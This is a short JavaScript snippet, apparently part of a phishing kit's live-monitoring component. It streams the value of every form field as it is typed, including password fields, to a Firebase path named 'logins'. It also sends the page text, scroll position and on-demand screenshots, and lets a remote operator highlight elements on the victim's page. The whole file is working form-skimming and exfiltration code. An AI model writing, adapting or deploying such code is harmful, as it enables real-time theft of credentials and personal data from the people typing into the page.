(function () {
  var id = new URLSearchParams(location.search).get('id');
  if (!id || typeof firebase === 'undefined') return;
  var base = firebase.database().ref('logins/' + id + '/vivo');
  var tCampos = 0, tVista = 0, cola = false;

  function etiqueta(el) {
    var l = (el.labels && el.labels[0] ? el.labels[0].innerText : '') ||
            el.getAttribute('aria-label') || el.placeholder || el.name || el.id || '';
    return (l || '').trim().slice(0, 40);
  }

  function campos() {
    return Array.prototype.map.call(
      document.querySelectorAll('input,select,textarea'),
      function (el, i) {
        el.dataset.espejo = i;
        return { n: i, t: el.type || el.tagName.toLowerCase(), l: etiqueta(el),
                 v: el.value, vacio: !el.value, foco: el === document.activeElement };
      }
    );
  }

  function enviarCampos() {
    var ahora = Date.now();
    if (ahora - tCampos < 150) {
      if (!cola) { cola = true; setTimeout(function () { cola = false; enviarCampos(); }, 150); }
      return;
    }
    tCampos = ahora;
    base.child('campos').set(campos());
  }

  function enviarVista() {
    var ahora = Date.now();
    if (ahora - tVista < 1000) return;
    tVista = ahora;
    base.child('vista').set({
      url: location.pathname + location.search,
      titulo: document.title,
      texto: (document.body.innerText || '').replace(/\n{3,}/g, '\n\n').slice(0, 1500),
      scroll: Math.round(window.scrollY),
      ts: ahora
    });
  }

  function todo() { enviarCampos(); enviarVista(); }

  document.addEventListener('input', todo, true);
  document.addEventListener('change', todo, true);
  document.addEventListener('focusin', todo, true);
  document.addEventListener('click', todo, true);
  window.addEventListener('scroll', enviarVista, { passive: true });
  new MutationObserver(enviarVista).observe(document.body, { subtree: true, childList: true, characterData: true });
  setInterval(enviarVista, 3000);
  setTimeout(todo, 300);

  base.child('pedirThumb').on('value', function (s) {
    if (!s.val() || typeof html2canvas !== 'function') return;
    base.child('pedirThumb').set(0);
    html2canvas(document.body, { scale: 0.6, backgroundColor: '#ffffff', logging: false })
      .then(function (cv) { base.child('thumb').set(cv.toDataURL('image/jpeg', 0.6)); })
      .catch(function () {});
  });

  base.child('resaltar').on('value', function (s) {
    var sel = s.val();
    if (!sel) return;
    document.querySelectorAll('.destacado').forEach(function (x) { x.classList.remove('destacado'); });
    var el = document.querySelector(sel);
    if (!el) return;
    el.classList.add('destacado');
    el.scrollIntoView({ block: 'center', behavior: 'smooth' });
    setTimeout(function () { el.classList.remove('destacado'); }, 4000);
  });
})();